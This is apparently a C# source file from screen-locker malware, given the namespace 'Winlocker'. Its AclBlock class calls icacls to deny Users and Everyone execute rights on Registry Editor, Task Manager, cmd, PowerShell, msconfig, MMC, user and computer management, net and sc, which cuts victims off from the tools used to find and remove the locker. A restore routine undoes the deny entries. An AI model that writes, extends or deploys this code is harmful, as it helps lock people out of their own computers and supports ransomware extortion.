namespace Winlocker;

internal static class AclBlock
{
    public static readonly string[] Targets =
    {
        @"C:\Windows\System32\regedit.exe",
        @"C:\Windows\System32\taskmgr.exe",
        @"C:\Windows\System32\cmd.exe",
        @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        @"C:\Windows\System32\msconfig.exe",
        @"C:\Windows\System32\mmc.exe",
        @"C:\Windows\System32\lusrmgr.msc",
        @"C:\Windows\System32\compmgmt.msc",
        @"C:\Windows\System32\net.exe",
        @"C:\Windows\System32\net1.exe",
        @"C:\Windows\System32\sc.exe"
    };

    public static void Apply()
    {
        foreach (var t in Targets)
        {
            if (!File.Exists(t)) continue;
            Shell.RunQuiet("icacls", $"\"{t}\" /deny \"Users:(X)\" /deny \"Everyone:(X)\"");
        }
        Logger.Write("acl applied");
    }

    public static void Restore()
    {
        foreach (var t in Targets)
        {
            if (!File.Exists(t)) continue;
            Shell.RunQuiet("icacls", $"\"{t}\" /remove:d \"Users\" /remove:d \"Everyone\"");
        }
        Logger.Write("acl restored");
    }
}
